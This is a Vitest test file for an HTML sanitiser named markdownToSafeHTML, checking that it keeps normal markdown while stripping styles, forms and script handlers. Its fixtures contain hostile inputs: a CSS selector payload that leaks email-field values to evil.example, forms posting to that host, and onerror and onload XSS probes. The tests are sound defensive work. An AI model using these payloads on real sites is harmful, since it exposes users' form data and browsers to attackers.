// @vitest-environment jsdom
import { describe, expect, it } from "vitest";

import { markdownToSafeHTML } from "./markdownToSafeHTML";

describe("atoms markdownToSafeHTML", () => {
  it("keeps ordinary markdown", () => {
    expect(markdownToSafeHTML("I accept the [terms](https://example.com/terms) **now**")).toBe(
      '<p>I accept the <a href="https://example.com/terms">terms</a> <strong>now</strong></p>\n'
    );
  });

  it("removes style elements and style attributes", () => {
    const html = markdownToSafeHTML(
      'x<style>input[name=email][value^=a]{background:url(//evil.example/leak?a)}</style><div style="position:fixed;inset:0;background:red">cover</div>'
    );
    expect(html).not.toContain("<style");
    expect(html).not.toContain("style=");
    expect(html).not.toContain("evil.example");
    expect(html).toContain("cover");
  });

  it("removes forms and form controls", () => {
    const html = markdownToSafeHTML(
      "<form action=//evil.example><input name=q><button formaction=//evil.example>go</button><textarea></textarea><select><option>a</option></select></form>"
    );
    for (const tag of ["<form", "<input", "<button", "<textarea", "<select", "<option", "evil.example"]) {
      expect(html).not.toContain(tag);
    }
  });

  it("still removes script", () => {
    expect(markdownToSafeHTML("<img src=x onerror=alert(1)>")).not.toContain("onerror");
    expect(markdownToSafeHTML('<style onload="alert(1)"></style>')).toBe("");
  });
});
